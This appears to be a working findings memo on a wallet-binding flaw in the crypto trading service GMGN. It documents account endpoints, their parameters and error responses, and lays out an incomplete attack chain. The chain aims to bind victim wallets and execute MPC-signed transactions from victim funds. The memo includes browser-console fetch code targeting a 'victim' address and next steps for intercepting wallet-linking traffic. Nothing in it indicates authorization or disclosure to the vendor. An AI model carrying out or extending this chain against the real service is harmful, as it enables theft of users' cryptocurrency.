# GMGN Critical Security Findings - July 10, 2026

## Executive Summary

We discovered a **potential wallet binding vulnerability** in GMGN's account system. The attack chain is partially complete - we can reach the backend wallet binding logic, but need to find the transaction initialization step.

## Discovered Endpoints

### 1. `/account/trade_token` (POST)
**Purpose:** Issues trade tokens for MPC wallet signing

**Required Params:**
```json
{
  "secret": "any_non_empty_value",  // validation bypassed with ANY value
  "wallet_address": "0x...",        // checked against eth_address/sol_address
  "chain": "bsc"                    // optional
}
```

**Responses:**
- `{"code":-109901,"message":"secret required"}` - no secret
- `{"code":-109901,"message":"wallet_address required for gmgn"}` - no wallet
- `{"code":40300000,"message":"wallet not owned by user"}` - wallet not in account

**Key Finding:** Validates wallet ownership against `eth_address`/`sol_address` fields (TG-linked wallets), NOT against `bot_*_address` (MPC wallets).

---

### 2. `/account/bind_wallet` (POST)
**Purpose:** Binds external wallet to account

**Required Params:**
```json
{
  "txn_id": "uuid-format",          // internal transaction ID
  "address": "0x...",               // wallet to bind
  "chain": "bsc",                   // bsc/sol/eth/tron
  "wallet_type": "evm"              // almost any value works
}
```

**Responses:**
- `{"code":-109901,"message":"invalid txn_id"}` - wrong format (not UUID)
- `{"code":-109901,"message":"invalid wallet_type"}` - missing/bad wallet_type
- `{"code":-101033,"message":"txn transaction result fail !"}` - UUID accepted but not found in DB

**Key Finding:** When we pass a UUID, it reaches the backend and tries to look it up. This means:
1. There's a transaction initiation step that creates the `txn_id`
2. The bind flow requires a valid pre-created transaction

---

### 3. `/account/user_info` (POST)
**Purpose:** Returns full account details

**Key Fields:**
```json
{
  "data": {
    "eth_address": "",               // EMPTY - TG linked wallet
    "sol_address": "",               // EMPTY - TG linked wallet  
    "tron_address": "",              // EMPTY - TG linked wallet
    "bot_bsc_address": "0x...",      // POPULATED - MPC wallet
    "bot_sol_address": "...",        // POPULATED - MPC wallet
    "bot_eth_address": "0x...",      // POPULATED - MPC wallet
    "user_id": "uuid",
    "uid": "81018514"
  }
}
```

**Key Finding:** `trade_token` checks `eth_address`/`sol_address` (empty), not `bot_*_address` (populated).

---

## Attack Chain (Incomplete)

```
1. [MISSING] Find/call the transaction init endpoint
   - Creates txn_id in GMGN's database
   - Associates it with a wallet address
   
2. [FOUND] Call /account/bind_wallet with txn_id + victim wallet
   - If txn_id is valid, might bind ANY wallet
   - No signature verification observed yet
   
3. [FOUND] Call /account/trade_token with bound wallet
   - Gets trade token for the now-"owned" wallet
   
4. [FOUND] Use trade token to trigger MPC signing
   - Execute transactions from victim wallet
```

## What's Missing

We need to find the endpoint that CREATES the `txn_id`. Possible locations:
- `/account/wallet/init` (404)
- `/account/bind_wallet/init` (404)
- Part of TG bot flow (not accessible from web)
- Part of WalletConnect flow

## Test From Browser

Open browser console on gmgn.ai and test:

```javascript
// 1. Test trade_token with your MPC wallet
fetch('/account/trade_token?device_id=...', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({
    secret: 'test',
    wallet_address: '0x0a4a0836142fcf94ce100b6d7790c50786ffbcff', // your bot_bsc
    chain: 'bsc'
  })
}).then(r => r.json()).then(console.log);

// 2. Test bind_wallet
fetch('/account/bind_wallet?device_id=...', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({
    txn_id: 'SESSION_ID_FROM_HAS_PASSKEY',
    address: '0xa7d4ffc4eca3c71af150ce302560a9d04a1d2b9f', // victim
    chain: 'bsc',
    wallet_type: 'evm'
  })
}).then(r => r.json()).then(console.log);
```

## Next Steps

1. **Capture browser traffic** when connecting external wallet via WalletConnect
2. **Intercept TG bot** wallet linking flow
3. **Find the init endpoint** that creates valid txn_id
4. **Test if txn_id validation** includes wallet address check

## Risk Assessment

If `bind_wallet` doesn't verify that the `txn_id` was created for the SAME wallet address being bound:
- **CRITICAL VULNERABILITY** - bind any wallet to any account
- Get trade_token for victim wallets
- Execute MPC-signed transactions from victim funds

---

*Generated: July 10, 2026*
